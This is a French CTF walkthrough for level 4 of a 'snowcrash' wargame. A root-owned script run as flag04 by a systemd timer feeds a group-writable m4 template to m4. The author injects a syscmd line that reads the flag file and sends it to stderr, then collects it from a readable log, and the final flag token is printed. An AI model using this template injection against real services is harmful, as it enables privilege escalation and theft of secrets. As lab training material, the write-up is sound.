Arrivé sur le niveau 4

Le README :
```sh
level04@snowcrash:~$ cat README
In the beginning was the Word.
```

Dans le dossier du niveau, un seul fichier :
```sh
level04@snowcrash:/opt/snowcrash/level04$ ls
babel.sh
```

Mes groupes — le point qui va tout conditionner :
```sh
level04@snowcrash:/opt/snowcrash/level04$ id
uid=1005(level04) gid=1007(level04) groups=1007(level04),987(babel),1001(levelgroup)
```
J'appartiens au groupe `babel`. À retenir.

Le `babel.sh` n'est pas lancé à la main : comme au level03, le déclencheur est planifié. Je cherche côté systemd :
```sh
level04@snowcrash:~$ systemctl list-timers --all
# ... babel.timer (toutes les minutes)
level04@snowcrash:/etc/systemd/system$ cat babel.service
[Unit]
Description=Babel configuration generator (one-shot)
After=network.target

[Service]
Type=oneshot
User=flag04
ExecStart=/opt/snowcrash/level04/babel.sh
StandardOutput=journal
StandardError=journal
```

Tout se noue ici :
- `User=flag04` → le script tourne en flag04.
- `Type=oneshot` déclenché par `babel.timer` → une exécution par tir, chaque minute.

Le script lui-même est root, non modifiable → inutile d'essayer de le réécrire :
```sh
level04@snowcrash:/opt/snowcrash/level04$ ls -l
-rwxr-xr-x 1 root root 4241 Jun  9 19:03 babel.sh
```

Je lis `babel.sh`. Le cœur du traitement :
```sh
TEMPLATE="/var/lib/babel/templates/template.m4"
# ...
m4 "${TEMPLATE}" > "${OUTPUT_CONF}" 2>> "${LOG_FILE}"
# puis validation de output.conf :
#   grep "^worker_processes"  → sinon restaure le backup
#   wc -l < 5 lignes          → sinon restaure le backup
```
Deux choses sautent aux yeux :
1. flag04 passe `template.m4` à **m4**.
2. stdout de m4 → `output.conf` (validé), mais **stderr de m4 → `/var/log/babel/babel.log`** (jamais validé, et lisible par moi).

Je vérifie les droits sur le template :
```sh
level04@snowcrash:/var/lib/babel/templates$ ls -l
-rw-rw-r-- 1 root babel 4763 Jun  9 19:03 template.m4
```
Propriétaire root, mais **groupe `babel` en `rw`** — et je suis dans `babel`. Donc je peux **écrire** dans le template que flag04 va traiter.

Point clé : `m4` n'est pas un simple chercher-remplacer, c'est un macro-processeur. Son builtin `syscmd` **exécute une commande shell** au moment où m4 parse le fichier. En l'appelant en clair dans le template, j'obtiens de l'exécution de code en flag04.

Différentes méthodes d'exfiltration — trois voies possibles, je retiens la dernière :

- **Recevoir dans `output.conf`** → ✗ : la sortie ne passe pas la validation (`worker_processes`, ≥ 5 lignes), le script restaure le backup par-dessus → la config (et donc le flag) est écrasée avant que je la lise.
- **Créer un fichier dans `/tmp`** → viable (pas testé, mais faisable) : la commande redirige elle-même vers un `/tmp/...` lisible par level04. Indépendant de la validation, mais laisse une trace sur le disque.
- **Rediriger la sortie standard de `cat` vers stderr** (ma méthode) : stderr de m4 part dans `/var/log/babel/babel.log` via le `2>>`, jamais validé et lisible. Le flag arrive dans le log sans toucher à `output.conf`.

`syscmd` ne réinjecte rien dans le flux m4 (contrairement à `esyscmd`) et je redirige tout vers stderr : la ligne n'ajoute aucun texte à `output.conf`, le gabarit reste valide. Je glisse ma ligne dans le template en gardant le reste intact :
```m4
syscmd(`cat /home/flag04/.flag 1>&2')
```

J'attends le prochain tir du timer, puis je lis le log :
```sh
level04@snowcrash:~$ cat /var/log/babel/babel.log
# le flag apparaît sur une ligne brute (via stderr de m4),
# pas préfixée par le "[babel]" de la fonction log() du script
```

La chaîne complète :
```
babel.timer (chaque minute)
  └─ babel.service  (User=flag04)
       └─ babel.sh
            └─ m4 /var/lib/babel/templates/template.m4   ← inscriptible via groupe babel
                 └─ syscmd(`cat /home/flag04/.flag 1>&2') ← exécuté en flag04
                      └─ flag → stderr → /var/log/babel/babel.log  (lisible, non validé)
```

La faille : un service privilégié (flag04) passe à `m4` un template inscriptible par level04 (groupe `babel`), et `m4` sait exécuter des commandes shell via `syscmd`. En redirigeant la sortie vers stderr, je récupère le flag dans le log sans dépendre des garde-fous qui ne surveillent que `output.conf`.


token level04 :
```sh
ne2searoevaevoem4ov4ar8ap
```
